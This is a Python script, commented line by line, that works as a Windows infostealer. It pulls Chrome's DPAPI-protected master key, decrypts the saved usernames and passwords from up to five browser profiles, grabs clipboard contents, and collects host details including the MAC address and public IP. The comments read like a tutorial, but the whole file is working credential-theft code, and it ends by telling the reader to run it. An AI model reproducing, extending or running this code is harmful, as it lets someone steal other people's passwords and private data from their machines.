import os
import json
# Provides functions for encoding and decoding data in Base64, a binary-to-text encoding scheme.
import base64
# Imports CryptUnprotectData from the win32crypt module, which is used to decrypt data encrypted by Windows Data Protection API (DPAPI).
from win32crypt import CryptUnprotectData
# Provides functions for high-level file operations like copying and removing files.
import shutil
import sqlite3
# Imports AES from the Crypto.Cipher module to perform AES encryption and decryption.
from Crypto.Cipher import AES
# Provides functions for interacting with the clipboard.
import pyperclip
# Provides functions to access underlying platform’s data.
import platform
import socket
# Provides functions for regular expression matching operations.
import re
# Provides functions to generate and work with UUIDs (Universal Unique Identifiers).
import uuid
# Provides functions to send HTTP requests, allowing interaction with web services.
import requests

# Defines a function to retrieve the decryption key used by Chrome to encrypt saved passwords.
def get_description_key():
    try:
        # Constructs the path to Chrome's Local State file.
        local_state_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local", "Google", "Chrome", "User Data", "Local State")
        # Opens the Local State file in read mode with UTF-8 encoding.
        with open(local_state_path, "r", encoding="utf-8") as file:
            # Parses the file's content as JSON.
            local_state = json.loads(file.read())
        # Decodes the Base64-encoded encryption key.
        encrypted_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
        # Removes the first 5 bytes from the key, as it contains metadata.
        encrypted_key = encrypted_key[5:]
        # Decrypts the key using CryptUnprotectData and returns it.
        return CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
    # Catches any exceptions that occur during the process
    except Exception as e:
        # Prints an error message if an exception occurs.
        print(f"Error obtaining decryption key: {e}")
        # Returns None if an exception occurs.
        return None

# Defines a function to decrypt the encrypted password using the retrieved key. The b in b"v10" or b"v11" makes the string a bytes literal instead of a regular string.
def decrypt_password(password,key):
    try:
        # Checks if the password uses the new encryption format.
        if password.startswith(b"v10") or password.startswith(b"v11"):
            # Extracts the initialization vector (IV) from the encrypted password. (12 bytes)
            iv = password[3:15]
            # Extracts the encrypted password, excluding metadata. Last 16 bytes before the end. it's extracting the authentication tag.
            encrypted_password = password[15:-16]
            # Creates a new AES cipher object in GCM mode using the key and IV. 
            cipher = AES.new(key, AES.MODE_GCM, iv)
            # Decrypts the password.
            decrypted_pass = cipher.decrypt(encrypted_password)
            # Decodes and returns the decrypted password.
            return decrypted_pass.decode()
        # If the password is in the old format.
        else:
            # Decrypts and returns the password using CryptUnprotectData.
            return CryptUnprotectData(password, None, None, None, 0)[1].decode()
    except Exception as e:
        print(f"Error decrypting password: {e}")
        return None


# Defines a function to extract passwords from Chrome.
def extract_browser_password():
    # Retrieves the decryption key.
    key = get_description_key()
    # Checks if the key retrieval was unsuccessful.
    if key is None:
        # Returns an empty list if the key is None.
        return []
    # Initializes an empty list to store credentials.
    credentials = []
    # Lists the Chrome profiles to check for stored passwords.
    profiles = ["Default", "Profile 1", "Profile 2", "Profile 3", "Profile 4"]
    # Constructs the base path to Chrome's user data directory. It's another way of constructing the path compared to the top. Both works. r = raw string.
    # A raw string treats backslashes (\) as literal characters, not as escape characters.
    base_path = os.path.join(os.environ["USERPROFILE"], r"AppData\local\Google\Chrome\User Data")
    # Iterates over each profile.
    for profile in profiles:
        # Constructs the path to the Login Data database file for the current profile.
        login_db_path = os.path.join(base_path, profile, "Login Data")
        # Checks if the Login Data file exists.
        if os.path.exists(login_db_path):
            try:
                # Copies the Login Data file to the current directory.
                shutil.copy2(login_db_path, "Login Data.db")
                # Connects to the copied Login Data database.
                conn = sqlite3.connect("Login Data.db")
                # Creates a cursor to execute SQL commands.
                cursor = conn.cursor()
                # Executes an SQL query to select the relevant columns from the logins table.
                cursor.execute("SELECT origin_url, username_value, password_value From logins")
                # Iterates over the rows returned by the query.
                for row in cursor.fetchall():
                    # Extracts the URL from the current row.
                    origin_url = row[0]
                    # Extracts the username from the current row.
                    username = row[1]
                    # Extracts the encrypted password from the current row.
                    encrypted_password = row[2]
                    # Decrypts the password using the retrieved key.
                    decrypted_password = decrypt_password(encrypted_password, key)
                    # Checks if the password was successfully decrypted.
                    if decrypted_password:
                        # Appends the extracted credentials to the list.
                        credentials.append({
                            "profile": profile,
                            "url": origin_url,
                            "username": username,
                            "password": decrypted_password
                        })
                # Closes the cursor.
                cursor.close()
                # Closes the database connection.
                conn.close()
            except Exception as e:
                print(f"Error extracting data from {profile}: {e}")
            finally:
                # Checks if the copied database file exists.
                if os.path.exists("Login Data.db"):
                    # Deletes the copied database file.
                    os.remove("Login Data.db")
    # Returns the list of extracted credentials.
    return credentials
                
def capture_clipboard():
    try:
        clipboard_content = pyperclip.paste()
        return clipboard_content
    except Exception as e:
        print(f"Error capturing clipboard content: {e}")
        return None

# Defines a function to collect and return system information.
def steal_system_info():
    try:
        # Collects various pieces of system information using functions from the platform, socket, and uuid modules.
        info = {
            "platform": platform.system, # Gets the name of the operating system.
            "platform-release": platform.release(), # Gets the OS release.
            "platform-version": platform.version(), # Gets the OS version.
            "architecture": platform.machine(), # Gets the machine architecture.
            "hostname": socket.gethostname(), # Gets the target hostname.
            "ip-address": socket.gethostbyname(socket.gethostname()), # Gets the IP address associated with the hostname.
            # Gets the MAC address by using a regular expression to format the UUID.
            "mac-address": ":".join(re.findall("..", "%012x" % uuid.getnode())),
            "processor": platform.processor(), # Gets the processor name.

        }
        # Starts a nested try block to handle potential errors in fetching the global IP address.
        try:
            # Sends a GET request to api.ipify.org to get the global IP address.
            response = requests.get("https://api.ipify.org?format=json")
            # Parses the response JSON to get the IP address.
            global_ip = response.json().get("ip", "N/A")
            # Adds the global IP address to the info dictionary.
            info["global-ip-address"] = global_ip
        except Exception as e:
            print(f"Error fetching global IP address.")
            #  Adds a placeholder to the info dictionary if the global IP address could not be fetched.
            info["global-ip-address"] = "Could not fetch global IP address"
        # Returns the collected system information.
        return info
    except Exception as e:
        # Prints an error message if an exception occurs.
        print("Error capturing system info.")
        return {}

if __name__ == "__main__":
    # Calls the function to extract browser passwords and stores the result in passwords.
    passwords = extract_browser_password()
    print("Extracted Browser Passwords: ")
    # Iterates over the extracted credentials.
    for cred in passwords:
        print(f"Profile: {cred["profile"]}") # Prints the profile name.
        print(f"URL: {cred["url"]}") # Prints the URL.
        print(f"Username: {cred["username"]}") # Prints the username.
        print(f"Password:  {cred["password"]}") # Prints the password.
        print('-' * 40) # Prints a separator line.
    
    # Calls the function to capture the clipboard content and stores the result in clipboard_content.
    clipboard_content = capture_clipboard()
    if clipboard_content:
        print("\nClipboard content: ")
        print(clipboard_content)
    
    # Calls the function to steal system information and stores the result in system_info.
    system_info = steal_system_info()
    print("\nSystem Information: ")
    # Iterates over the system information dictionary.
    for key, value in system_info.items():
        # Prints each key-value pair of the system information.
        print(f"{key}:{value}")

# run the script normally and it should work